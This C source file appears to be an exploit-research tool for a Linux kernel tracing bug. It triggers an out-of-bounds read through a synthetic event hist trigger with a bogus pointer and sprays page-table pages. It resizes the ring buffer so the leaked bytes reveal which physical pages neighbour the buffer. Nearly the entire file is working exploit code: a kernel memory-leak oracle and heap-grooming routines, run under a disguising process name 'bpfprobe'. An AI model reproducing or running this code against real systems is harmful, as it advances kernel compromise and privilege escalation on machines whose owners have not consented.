// SPDX-License-Identifier: MPL-2.0
// Copyright (C) 2026 UNNUM-769c88155844 research contributors
/* oracle769c.c - UNNUM-769c88155844 A1: read-only print_synth_event OOB read
 * oracle.
 *
 * A synthetic event with a dynamic string field (char[] o) is triggered with a
 * constant hist var ptr=0x1000 (unmapped user address).  fetch_store_strlen_user
 * returns 0 on fault, so the event is reserved with len 0 (20 bytes total) and
 * print_synth_event() prints "%s" from entry+16 (ring T+20) onward until NUL.
 *
 * Modes:
 *   inpage : place the event at T=0 after a prefill marker + reset; entry+16
 *            points at ring offset 20 which holds prefill bytes -> read trace
 *            text and verify the leaked bytes equal the prefill (OOB read of
 *            ring page, same page, no writes outside ring data area).
 *   cross  : shrink ring to 2 pages/CPU, spray 2MB-aligned PTE pages (read
 *            faults only), grow to 3 pages; for each of the 3 ring pages place
 *            the event at T=4060 (entry+16 = ring 4080 = physical neighbour
 *            page offset 0), read trace text; if the neighbour is one of our
 *            sprayed PTE pages the printed bytes are PTE_zero low 4 bytes
 *            c3 2f 14 ca (then NUL) -> neighbour ownership oracle, read-only.
 *   all    : inpage then cross.
 *
 * No OOB write is performed by this tool.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#define TR          "/sys/kernel/tracing"
#define TRIG        TR "/events/kmem/rss_stat/trigger"
#define SYNTH       TR "/synthetic_events"
#define TRACE       TR "/trace"
#define TRACING_ON  TR "/tracing_on"
#define HIST        TR "/events/kmem/rss_stat/hist"
#define PTE_ZERO    0x01600000ca142fc3ULL

static int g_fail = 0;
static int g_tcpu = 6;
static int g_pid = 0;
static int g_marker_fd = -1, g_on_fd = -1, g_stats_fd = -1;
static int g_orig_buf_kb = 0;
static int g_syn_created = 0, g_syn_enable = 0;
static int g_hist_added = 0, g_meas_added = 0;
static char g_hist[512], g_meas_hist[256];
static uint8_t *g_pool = NULL;
static size_t g_pool_off = 0, g_pool_sz = 0;
static char g_mbuf[4096];
static char g_tbuf[65536];
static char g_obuf[8192];
static char g_tb[4096];
static char g_hbuf[16384];
static uint8_t g_mb[94];
static uint8_t *g_spray[8];
static int g_spray_n = 0;
static uint8_t *g_spray_b = NULL;
static int g_spray_b_n = 0;

static void logmsg(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    fputs("ORACLE769C: ", stdout);
    vfprintf(stdout, fmt, ap);
    fputc('\n', stdout);
    fflush(stdout);
    va_end(ap);
}
static void check(int cond, const char *name) {
    if (cond) logmsg("CHECK PASS %s", name);
    else { logmsg("CHECK FAIL %s", name); g_fail++; }
}
static int write_append(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_APPEND);
    if (fd < 0) { logmsg("open_append %s: %s", path, strerror(errno)); return -1; }
    ssize_t n = write(fd, s, strlen(s));
    int e = errno; close(fd);
    if (n != (ssize_t)strlen(s)) { logmsg("write_append %s rc=%zd e=%d", path, n, e); return -1; }
    return 0;
}
static int write_plain(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_TRUNC);
    if (fd < 0) { logmsg("open_plain %s: %s", path, strerror(errno)); return -1; }
    ssize_t n = write(fd, s, strlen(s));
    int e = errno; close(fd);
    if (n != (ssize_t)strlen(s)) { logmsg("write_plain %s rc=%zd e=%d", path, n, e); return -1; }
    return 0;
}
static int tracing_set(int on) {
    if (g_on_fd < 0) return -1;
    char c = on ? '1' : '0';
    ssize_t n = pwrite(g_on_fd, &c, 1, 0);
    return n == 1 ? 0 : -1;
}
static int reset_trace(void) {
    int fd = open(TRACE, O_WRONLY | O_TRUNC);
    if (fd < 0) return -1;
    close(fd);
    return 0;
}
static int read_file(const char *path, char *buf, size_t sz) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    ssize_t n = read(fd, buf, sz - 1);
    int e = errno; close(fd);
    if (n < 0) { errno = e; return -1; }
    buf[n] = 0;
    return (int)n;
}
static int read_stats(long *entries, long *bytes) {
    static char buf[1024];
    ssize_t n = pread(g_stats_fd, buf, sizeof(buf) - 1, 0);
    if (n <= 0) return -1;
    buf[n] = 0;
    *entries = -1; *bytes = -1;
    char *p = strstr(buf, "entries:");
    if (p) *entries = strtol(p + 8, NULL, 10);
    p = strstr(buf, "bytes:");
    if (p) *bytes = strtol(p + 6, NULL, 10);
    return (*entries >= 0 && *bytes >= 0) ? 0 : -1;
}
static int pool_init(void) {
    g_pool_sz = 16 << 20;
    g_pool = mmap(NULL, g_pool_sz, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (g_pool == MAP_FAILED) { g_pool = NULL; return -1; }
    g_pool_off = 0;
    return 0;
}
static int fault_page(void) {
    if (!g_pool || g_pool_off + 4096 > g_pool_sz) return -1;
    volatile uint8_t *p = g_pool + g_pool_off;
    g_pool_off += 4096;
    *p = 0x5a;
    return 0;
}
static int pin_cpu(int cpu) {
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    if (sched_setaffinity(0, sizeof(set), &set) != 0) {
        logmsg("sched_setaffinity(%d) failed: %s", cpu, strerror(errno));
        return -1;
    }
    return 0;
}
static void __attribute__((noinline)) touch_stack(int depth) {
    volatile char buf[4096];
    buf[0] = (char)depth; buf[4095] = (char)depth;
    if (depth > 0) touch_stack(depth - 1);
}
static int pad_write(int cnt) {
    ssize_t n = write(g_marker_fd, g_mbuf, (size_t)cnt);
    if (n != cnt) {
        logmsg("marker write cnt=%d rc=%zd errno=%d (%s)", cnt, n, errno, strerror(errno));
        return -1;
    }
    return 0;
}
static uint64_t parse_hist_size_max(void) {
    char *buf = g_hbuf;
    if (read_file(HIST, buf, sizeof(g_hbuf)) < 0) return 0;
    uint64_t best = 0;
    char *p = buf;
    while ((p = strstr(p, "{ size:")) != NULL) {
        p += 7;
        while (*p == ' ') p++;
        char *end = NULL;
        unsigned long long v = strtoull(p, &end, 16);
        if (end != p && v > best) best = (uint64_t)v;
        if (end == p) p++; else p = end;
    }
    return best;
}

/* ---------------- synth event + hist trigger ---------------- */
static int setup_oracle(void) {
    if (write_append(SYNTH, "oracle char[] o") != 0) { logmsg("ABORT synth create"); return -1; }
    g_syn_created = 1;
    if (write_append(TRIG, "enable_event:synthetic:oracle") != 0) { logmsg("ABORT enable_event"); return -1; }
    g_syn_enable = 1;
    fault_page(); /* warm-up: clear SOFT_DISABLED */
    logmsg("oracle synth ready");
    return 0;
}
static int measure_S(uint64_t *out) {
    snprintf(g_meas_hist, sizeof(g_meas_hist),
             "hist:keys=size.hex if common_pid == %d && member == 1", g_pid);
    if (write_append(TRIG, g_meas_hist) != 0) return -1;
    g_meas_added = 1;
    if (fault_page() != 0) return -1;
    uint64_t s = parse_hist_size_max();
    {
        char s2[300];
        snprintf(s2, sizeof(s2), "!%s", g_meas_hist);
        write_append(TRIG, s2);
        g_meas_added = 0;
    }
    if (s == 0) return -1;
    *out = s;
    return 0;
}
static int arm_hist(uint64_t s_next) {
    snprintf(g_hist, sizeof(g_hist),
             "hist:keys=common_pid:ptr=0x1000:onmatch(kmem.rss_stat).oracle($ptr) if common_pid == %d && member == 1 && size == 0x%llx",
             g_pid, (unsigned long long)s_next);
    if (write_append(TRIG, g_hist) != 0) return -1;
    g_hist_added = 1;
    {
        read_file(TRIG, g_tb, sizeof(g_tb));
        if (!strstr(g_tb, ".oracle($ptr)")) {
            logmsg("hist not registered: [%s]", g_tb);
            return -1;
        }
    }
    return 0;
}
static void disarm_hist(void) {
    if (g_hist_added) {
        char s[600];
        snprintf(s, sizeof(s), "!%s", g_hist);
        write_append(TRIG, s);
        g_hist_added = 0;
    }
}
/* trace_pipe (per-cpu) uses tracing_open_pipe -> no buffer_iter -> ring_buffer_peek
 * returns a pointer into the ring page itself (unlike `trace`, whose iterator
 * copies the event into iter->event and would hide the physical neighbour). */
static int read_trace_text(void) {
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe", g_tcpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0) return -1;
    int total = 0;
    for (int i = 0; i < 8 && total < (int)sizeof(g_tbuf) - 1; i++) {
        ssize_t n = read(fd, g_tbuf + total, sizeof(g_tbuf) - 1 - total);
        if (n > 0) { total += (int)n; continue; }
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) break;
        if (n <= 0) break;
    }
    close(fd);
    g_tbuf[total] = 0;
    return total;
}
/* extract bytes printed after "oracle: o=" until '\n' (raw bytes) */
static int parse_oracle_bytes(uint8_t *out, int outsz) {
    char *p = strstr(g_tbuf, "oracle:");
    if (!p) return -1;
    p = strstr(p, "o=");
    if (!p) return -2;
    p += 2;
    int n = 0;
    while (*p && *p != '\n' && n < outsz) { out[n++] = (uint8_t)*p++; }
    return n;
}
static void log_bytes(const char *tag, const uint8_t *b, int n) {
    char line[1024];
    int pos = 0;
    pos += snprintf(line + pos, sizeof(line) - pos, "%s len=%d hex=", tag, n);
    int lim = n < 64 ? n : 64;
    for (int i = 0; i < lim && pos < (int)sizeof(line) - 8; i++)
        pos += snprintf(line + pos, sizeof(line) - pos, "%02x", b[i]);
    if (n > lim) pos += snprintf(line + pos, sizeof(line) - pos, "...");
    logmsg("%s", line);
}

/* ---------------- PTE spray (read faults only) ---------------- */
static uint8_t *spray_pte_pages(int regions, const char *tag) {
    size_t len = (size_t)regions * (2u << 20) + (2u << 20);
    uint8_t *raw = mmap(NULL, len, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
    if (raw == MAP_FAILED) { logmsg("spray mmap failed: %s", strerror(errno)); return NULL; }
    uintptr_t base = ((uintptr_t)raw + (2u << 20) - 1) & ~(uintptr_t)((2u << 20) - 1);
    for (int i = 0; i < regions; i++) {
        volatile uint8_t *p = (volatile uint8_t *)(base + (uintptr_t)i * (2u << 20));
        (void)*p;
        (void)p[4096]; /* page 1: second zero-page PTE as ownership signature */
    }
    logmsg("spray[%s] done: regions=%d base=0x%llx", tag, regions, (unsigned long long)base);
    return (uint8_t *)base;
}

static void cleanup(void) {
    logmsg("cleanup: start");
    write_plain(TRACING_ON, "0");
    disarm_hist();
    if (g_meas_added) {
        char s[300];
        snprintf(s, sizeof(s), "!%s", g_meas_hist);
        write_append(TRIG, s);
        g_meas_added = 0;
    }
    if (g_syn_enable) {
        char ee[128];
        snprintf(ee, sizeof(ee), "!enable_event:synthetic:oracle");
        write_append(TRIG, ee);
        g_syn_enable = 0;
        write_append(TRIG, "disable_event:synthetic:oracle");
        fault_page();
        write_append(TRIG, "!disable_event:synthetic:oracle");
    }
    if (g_syn_created) {
        write_append(SYNTH, "!oracle");
        g_syn_created = 0;
    }
    {
        char b[32];
        snprintf(b, sizeof(b), "%d", g_orig_buf_kb);
        write_plain(TR "/buffer_size_kb", b);
    }
    reset_trace();
    logmsg("cleanup: done");
}

static int precheck(void) {
    char buf[4096];
    int ok = 1;
    if (read_file(TRACING_ON, buf, sizeof(buf)) < 0 || atoi(buf) != 0) { logmsg("PRECHECK tracing_on != 0"); ok = 0; }
    if (read_file(SYNTH, buf, sizeof(buf)) < 0 ||
        strstr(buf, "oracle") || strstr(buf, "cc_s") || strstr(buf, "cc769")) {
        logmsg("PRECHECK our synth names present: [%s]", buf); ok = 0;
    }
    if (read_file(TRIG, buf, sizeof(buf)) < 0 ||
        strstr(buf, "hist:") || strstr(buf, "enable_event:") || strstr(buf, "disable_event:")) {
        logmsg("PRECHECK trigger active: [%s]", buf); ok = 0;
    }
    if (read_file(TR "/events/kmem/rss_stat/enable", buf, sizeof(buf)) < 0 || atoi(buf) != 0) { logmsg("PRECHECK rss_stat enable != 0"); ok = 0; }
    if (read_file(TR "/options/overwrite", buf, sizeof(buf)) < 0 || atoi(buf) != 1) { logmsg("PRECHECK overwrite != 1"); ok = 0; }
    if (read_file(TR "/buffer_size_kb", buf, sizeof(buf)) < 0) { logmsg("PRECHECK no buffer_size_kb"); ok = 0; }
    else g_orig_buf_kb = atoi(buf);
    if (g_orig_buf_kb <= 0) { logmsg("PRECHECK bad buffer_size_kb=%d", g_orig_buf_kb); ok = 0; }
    if (!ok) return -1;
    logmsg("PRECHECK ok buffer=%d", g_orig_buf_kb);
    return 0;
}

/* ---------------- Test 1: in-page prefilled oracle ---------------- */
static int test_inpage(void) {
    logmsg("=== test_inpage: start ===");
    uint64_t S_m = 0;
    if (measure_S(&S_m) != 0) { logmsg("inpage: measure failed"); return -1; }
    uint64_t S_next = S_m + 0x1000;
    logmsg("inpage: S_m=0x%llx S_next=0x%llx", (unsigned long long)S_m, (unsigned long long)S_next);
    if (arm_hist(S_next) != 0) { logmsg("inpage: arm failed"); return -1; }

    /* prefill: marker at T=0 whose buf starts at ring 20; embed NUL at 60 */
    reset_trace();
    if (tracing_set(1) != 0) { logmsg("inpage: tracing_set(1) failed"); return -1; }
    ssize_t wn = write(g_marker_fd, g_mb, sizeof(g_mb));
    if (wn != (ssize_t)sizeof(g_mb)) { logmsg("inpage: prefill marker write rc=%zd e=%d", wn, errno); tracing_set(0); return -1; }
    tracing_set(0);
    reset_trace(); /* write pointer back to 0; data bytes kept */
    {
        long e = -1, b = -1;
        read_stats(&e, &b);
        logmsg("inpage: pre-trigger stats %ld/%ld (expect 0/0)", e, b);
        check(e == 0 && b == 0, "inpage_pre_stats_0_0");
    }
    if (tracing_set(1) != 0) return -1;
    if (fault_page() != 0) { tracing_set(0); return -1; }
    tracing_set(0);
    {
        long e2 = -1, b2 = -1;
        read_stats(&e2, &b2);
        logmsg("inpage: post-trigger stats %ld/%ld (expect 1/20)", e2, b2);
        check(e2 == 1 && b2 == 20, "inpage_post_stats_1_20");
    }
    disarm_hist();
    int tn = read_trace_text();
    if (tn < 0) { logmsg("inpage: trace read failed: %s", strerror(errno)); return -1; }
    logmsg("inpage: trace text n=%d", tn);
    {
        char dbg[1200];
        int dp = 0;
        char *op = strstr(g_tbuf, "oracle");
        if (!op) op = g_tbuf;
        for (int i = 0; i < 400 && op[i] && dp < (int)sizeof(dbg) - 8; i++) {
            unsigned char c = (unsigned char)op[i];
            if (c >= 32 && c < 127) dbg[dp++] = (char)c;
            else dp += snprintf(dbg + dp, sizeof(dbg) - dp, "\\x%02x", c);
        }
        dbg[dp] = 0;
        logmsg("inpage: trace around oracle: %s", dbg);
    }
    int n = parse_oracle_bytes((uint8_t *)g_obuf, sizeof(g_obuf));
    log_bytes("inpage: oracle bytes", (const uint8_t *)g_obuf, n < 0 ? 0 : n);
    int ok = (n == 60);
    for (int i = 0; ok && i < n; i++) if ((uint8_t)g_obuf[i] != 'A') ok = 0;
    check(ok, "inpage_oracle_reads_prefill_60A");
    reset_trace();
    logmsg("=== test_inpage: %s ===", ok ? "PASS" : "FAIL");
    return ok ? 0 : -1;
}

/* ---------------- Test 2: cross-page neighbour signature ---------------- */
static int test_cross(int spray_n, int spray_b) {
    logmsg("=== test_cross: start (spray_n=%d spray_b=%d) ===", spray_n, spray_b);
    int orig_kb = g_orig_buf_kb;
    if (g_orig_buf_kb < 16384) {
        if (write_plain(TR "/buffer_size_kb", "16384") != 0) { logmsg("ABORT set 16384"); return -1; }
        char cur[64];
        read_file(TR "/buffer_size_kb", cur, sizeof(cur));
        logmsg("set buffer_size_kb -> %s", cur);
    }
    if (write_plain(TR "/buffer_size_kb", "7") != 0) { logmsg("ABORT shrink"); return -1; }
    {
        char cur[64]; read_file(TR "/buffer_size_kb", cur, sizeof(cur));
        logmsg("shrink: buffer_size_kb=%s", cur);
        check(atoi(cur) == 7, "shrink_to_2_pages");
    }
    g_spray_n = spray_n;
    for (int c = 0; c < 8; c++) {
        pin_cpu(c);
        uint8_t *sb = spray_pte_pages(spray_n, "A");
        if (sb == NULL) { logmsg("ABORT spray cpu%d", c); return -1; }
        g_spray[c] = sb;
    }
    pin_cpu(g_tcpu);
    if (write_plain(TR "/buffer_size_kb", "11") != 0) { logmsg("ABORT grow"); return -1; }
    {
        char cur[64]; read_file(TR "/buffer_size_kb", cur, sizeof(cur));
        logmsg("grow: buffer_size_kb=%s", cur);
        check(atoi(cur) == 11, "grow_to_3_pages");
    }
    if (spray_b > 0) {
        pin_cpu(g_tcpu);
        g_spray_b = spray_pte_pages(spray_b, "B");
        g_spray_b_n = spray_b;
    }

    static const uint8_t sig[4] = {0xc3, 0x2f, 0x14, 0xca};
    int hits = 0;
    for (int i = 0; i < 3; i++) {
        uint64_t S_m = 0;
        if (measure_S(&S_m) != 0) { logmsg("cross: target %d measure failed", i); break; }
        uint64_t S_next = S_m + 0x1000;
        if (arm_hist(S_next) != 0) { logmsg("cross: target %d arm failed", i); break; }
        reset_trace();
        if (tracing_set(1) != 0) { logmsg("cross: tracing_set(1) failed"); break; }
        int padfail = 0;
        for (int p = 0; p < i && !padfail; p++) {
            for (int k = 0; k < 34 && !padfail; k++) if (pad_write(94) != 0) padfail = 1;
            if (!padfail) { if (pad_write(110) != 0) padfail = 1; } /* 34*116+136 = 4080 */
        }
        for (int k = 0; k < 35 && !padfail; k++) if (pad_write(94) != 0) padfail = 1; /* 35*116 = 4060 */
        if (padfail) { tracing_set(0); disarm_hist(); logmsg("cross: target %d padding failed", i); break; }
        tracing_set(0);
        long exp_e = 35L * (i + 1), exp_b = 4080L * i + 4060L;
        {
            long e = -1, b = -1;
            read_stats(&e, &b);
            logmsg("cross: target %d pre-trigger stats %ld/%ld (expect %ld/%ld)", i, e, b, exp_e, exp_b);
            if (!(e == exp_e && b == exp_b)) {
                logmsg("cross: target %d pre-trigger mismatch, skip", i);
                disarm_hist();
                continue;
            }
        }
        if (tracing_set(1) != 0) { disarm_hist(); break; }
        if (fault_page() != 0) { tracing_set(0); disarm_hist(); break; }
        tracing_set(0);
        {
            long e2 = -1, b2 = -1;
            read_stats(&e2, &b2);
            logmsg("cross: target %d post-trigger stats %ld/%ld (expect %ld/%ld)", i, e2, b2, exp_e + 1, exp_b + 20);
            check(e2 == exp_e + 1 && b2 == exp_b + 20, "cross_post_stats");
        }
        disarm_hist();
        if (read_trace_text() < 0) { logmsg("cross: target %d trace read failed: %s", i, strerror(errno)); break; }
        int n = parse_oracle_bytes((uint8_t *)g_obuf, sizeof(g_obuf));
        char tag[64];
        snprintf(tag, sizeof(tag), "cross: target %d oracle bytes", i);
        log_bytes(tag, (const uint8_t *)g_obuf, n < 0 ? 0 : n);
        int is_sig = (n == 4 && memcmp(g_obuf, sig, 4) == 0);
        if (is_sig) {
            hits++;
            logmsg("cross: target %d HIT PTE_ZERO_SIGNATURE (neighbour is our PTE page)", i);
        } else {
            logmsg("cross: target %d miss (not our PTE page signature)", i);
        }
        reset_trace();
    }
    check(hits > 0, "cross_neighbour_signature_found");
    logmsg("=== test_cross: hits=%d ===", hits);
    /* restore original buffer size */
    {
        char b[32];
        snprintf(b, sizeof(b), "%d", orig_kb);
        write_plain(TR "/buffer_size_kb", b);
    }
    return hits > 0 ? 0 : -1;
}


/* rot: probe target 0 three times in a row (read-only) to test whether the
 * ring reader page rotation makes consecutive target-0 probes read different
 * physical neighbour pages. */
static int test_rot(int spray_n, int spray_b) {
    logmsg("=== test_rot: start (spray_n=%d spray_b=%d) ===", spray_n, spray_b);
    int orig_kb = g_orig_buf_kb;
    if (g_orig_buf_kb < 16384) {
        if (write_plain(TR "/buffer_size_kb", "16384") != 0) { logmsg("ABORT set 16384"); return -1; }
    }
    if (write_plain(TR "/buffer_size_kb", "7") != 0) { logmsg("ABORT shrink"); return -1; }
    g_spray_n = spray_n;
    for (int c = 0; c < 8; c++) {
        pin_cpu(c);
        uint8_t *sb = spray_pte_pages(spray_n, "A");
        if (sb == NULL) { logmsg("ABORT spray cpu%d", c); return -1; }
        g_spray[c] = sb;
    }
    pin_cpu(g_tcpu);
    if (write_plain(TR "/buffer_size_kb", "11") != 0) { logmsg("ABORT grow"); return -1; }
    if (spray_b > 0) {
        pin_cpu(g_tcpu);
        uint8_t *sb = spray_pte_pages(spray_b, "B");
        if (sb) { g_spray_b = sb; g_spray_b_n = spray_b; }
    }
    static const uint8_t sig[4] = {0xc3, 0x2f, 0x14, 0xca};
    for (int k = 0; k < 10; k++) {
        uint64_t S_m = 0;
        if (measure_S(&S_m) != 0) { logmsg("rot: probe %d measure failed", k); break; }
        uint64_t S_next = S_m + 0x1000;
        if (arm_hist(S_next) != 0) { logmsg("rot: probe %d arm failed", k); break; }
        reset_trace();
        if (tracing_set(1) != 0) { logmsg("rot: probe %d tracing_set(1) failed", k); break; }
        int padfail = 0;
        for (int j = 0; j < 35 && !padfail; j++) if (pad_write(94) != 0) padfail = 1;
        if (padfail) { tracing_set(0); disarm_hist(); logmsg("rot: probe %d padding failed", k); break; }
        tracing_set(0);
        long exp_e = 35, exp_b = 4060;
        {
            long e = -1, b = -1;
            read_stats(&e, &b);
            logmsg("rot: probe %d pre-trigger stats %ld/%ld (expect %ld/%ld)", k, e, b, exp_e, exp_b);
            if (!(e == exp_e && b == exp_b)) {
                logmsg("rot: probe %d pre-trigger mismatch, skip", k);
                disarm_hist();
                continue;
            }
        }
        if (tracing_set(1) != 0) { disarm_hist(); break; }
        if (fault_page() != 0) { tracing_set(0); disarm_hist(); break; }
        tracing_set(0);
        {
            long e2 = -1, b2 = -1;
            read_stats(&e2, &b2);
            logmsg("rot: probe %d post-trigger stats %ld/%ld (expect %ld/%ld)", k, e2, b2, exp_e + 1, exp_b + 20);
            check(e2 == exp_e + 1 && b2 == exp_b + 20, "rot_post_stats");
        }
        disarm_hist();
        if (read_trace_text() < 0) { logmsg("rot: probe %d trace read failed: %s", k, strerror(errno)); break; }
        int n = parse_oracle_bytes((uint8_t *)g_obuf, sizeof(g_obuf));
        char tag[64];
        snprintf(tag, sizeof(tag), "rot: probe %d oracle bytes", k);
        log_bytes(tag, (const uint8_t *)g_obuf, n < 0 ? 0 : n);
        int is_sig = (n == 4 && memcmp(g_obuf, sig, 4) == 0);
        logmsg("rot: probe %d %s", k, is_sig ? "HIT PTE_ZERO_SIGNATURE" : "miss");
        reset_trace();
    }
    logmsg("=== test_rot: done ===");
    {
        char b[32];
        snprintf(b, sizeof(b), "%d", orig_kb);
        write_plain(TR "/buffer_size_kb", b);
    }
    return 0;
}

int main(int argc, char **argv) {
    const char *mode = (argc > 1) ? argv[1] : "all";
    int spray_n = (argc > 2) ? atoi(argv[2]) : 3968;
    int spray_b = (argc > 3) ? atoi(argv[3]) : 8;
    g_pid = (int)syscall(SYS_gettid);
    prctl(PR_SET_NAME, "bpfprobe", 0, 0, 0);
    logmsg("start tid=%d uid=%d mode=%s cpu=%d", g_pid, (int)getuid(), mode, g_tcpu);
    if (precheck() != 0) { logmsg("ABORT precheck"); return 2; }
    if (pin_cpu(g_tcpu) != 0) { logmsg("ABORT pin"); return 2; }
    if (pool_init() != 0) { logmsg("ABORT pool"); return 2; }
    memset(g_mbuf, 'A', sizeof(g_mbuf));
    memset(g_hist, 0, sizeof(g_hist));
    memset(g_meas_hist, 0, sizeof(g_meas_hist));
    memset(g_tbuf, 0, sizeof(g_tbuf));
    memset(g_obuf, 0, sizeof(g_obuf));
    memset(g_tb, 0, sizeof(g_tb));
    memset(g_hbuf, 0, sizeof(g_hbuf));
    memset(g_mb, 'A', sizeof(g_mb));
    g_mb[60] = 0;
    memset(g_mb + 61, 'B', sizeof(g_mb) - 61);
    touch_stack(16);
    g_marker_fd = open(TR "/trace_marker", O_WRONLY);
    if (g_marker_fd < 0) { logmsg("ABORT marker: %s", strerror(errno)); return 2; }
    g_on_fd = open(TRACING_ON, O_WRONLY);
    if (g_on_fd < 0) { logmsg("ABORT tracing_on fd: %s", strerror(errno)); return 2; }
    {
        char p[128];
        snprintf(p, sizeof(p), TR "/per_cpu/cpu%d/stats", g_tcpu);
        g_stats_fd = open(p, O_RDONLY);
        if (g_stats_fd < 0) { logmsg("ABORT stats: %s", strerror(errno)); return 2; }
    }
    if (setup_oracle() != 0) { cleanup(); return 3; }
    /* pre-touch all user buffers used between measurement and trigger so no
     * anonymous page fault shifts the rss_stat size filter */
    { long te = 0, tb2 = 0; read_stats(&te, &tb2); }
    (void)parse_hist_size_max();
    read_file(TRIG, g_tb, sizeof(g_tb));

    int rc = 0;
    if (strcmp(mode, "inpage") == 0) {
        if (test_inpage() != 0) rc = 1;
    } else if (strcmp(mode, "cross") == 0) {
        if (test_cross(spray_n, spray_b) != 0) rc = 1;
    } else if (strcmp(mode, "rot") == 0) {
        if (test_rot(spray_n, spray_b) != 0) rc = 1;
    } else {
        if (test_inpage() != 0) rc = 1;
        if (test_cross(spray_n, spray_b) != 0) rc = 1;
    }
    cleanup();
    logmsg("RESULT fail_count=%d rc=%d", g_fail, rc);
    return (g_fail || rc) ? 1 : 0;
}
